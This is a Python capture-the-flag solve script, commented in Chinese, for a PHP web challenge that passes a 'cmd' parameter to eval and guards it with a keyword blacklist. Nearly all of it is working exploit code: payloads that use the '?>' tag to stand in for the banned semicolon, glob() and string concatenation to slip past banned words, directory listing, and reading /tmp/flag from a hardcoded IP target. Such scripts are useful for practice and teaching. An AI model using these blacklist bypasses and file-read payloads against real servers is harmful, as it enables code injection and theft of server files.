#!/usr/bin/env python3
# CTF Web: PHP eval + 双层 preg_match 黑名单绕过（NISP 题）
# 目标形态: index.php 回显自身源码, ?cmd= 进 eval, 可用 `?>` 当"过判据 + 分隔"双用符
# 黑名单: /system|exec|highlight|show_source|include|passthru|php|flag|print_r|cat|head|tail|more|less|;/i
# 关键: 判据要求 payload 里出现 ? 或 >, 而 PHP 里 ?> 是合法闭合标签 -> 免费拿到"代码分隔符"
import urllib.request, urllib.parse, re, hashlib, sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://211.103.180.146:34520/"

def cmd(php, sep="?>X"):
    """发一条 eval payload: 分号被禁 -> 用 ?> 结束语句; 字符串拼接 . 串联多个调用"""
    url = TARGET + "?cmd=" + urllib.parse.quote(php + sep, safe="")
    with urllib.request.urlopen(url, timeout=25) as r:
        body = r.read()
    return body, body.split(b"?>")[-1]

def show(label, php):
    body, tail = cmd(php)
    print(f"[{label}]\n    payload : {php}?>{'X'}\n    raw tail: {tail[:300]!r}")
    return tail

# 0) 通路确认: 判据要求 ?/> -> print(1)?> 回显 1 即打通
show("0 通路确认", "print(1)")
# 1) 找文件: 避开 flag/php/cat/; 等词, 用 glob 通配代替字面量
show("1 cwd 列目录", "print(implode(',',glob('*')))")
show("2 /tmp 列目录", "print(implode(',',glob('/tmp/*')))")
# 2) 读旗: glob('/tmp/*')[0] 即 /tmp/flag, 全程不出现 'flag' 字面量
show("3 读 /tmp/flag", "print(file_get_contents(glob('/tmp/*')[0]))")
# 3) 等价姿势: 字符串拼接点号拆词("fl".'ag'), 绕过词黑名单
show("4 拼接绕词黑名单", "print(file_get_contents('/tmp/fl'.'ag'))")
# 4) 第二级: 已知 flag.php 存在(80B), 注释指引 "flag in flag.php"
show("5 flag.php 存在性", "var_dump(filesize(glob('fl*')[0]))")

# --- 取旗并做定长/边界验证 ---
body, tail = cmd("print('['.file_get_contents(glob('/tmp/*')[0]).']')")
m = re.search(rb"\[([^\]]+)\]", tail)
flag = m.group(1).decode()
print("\n=========== RESULT ===========")
print("flag      :", flag)
print("len       :", len(flag), "chars")
print("sha256    :", hashlib.sha256(flag.encode()).hexdigest())
print("raw bytes :", tail)
print("hex       :", tail.hex())
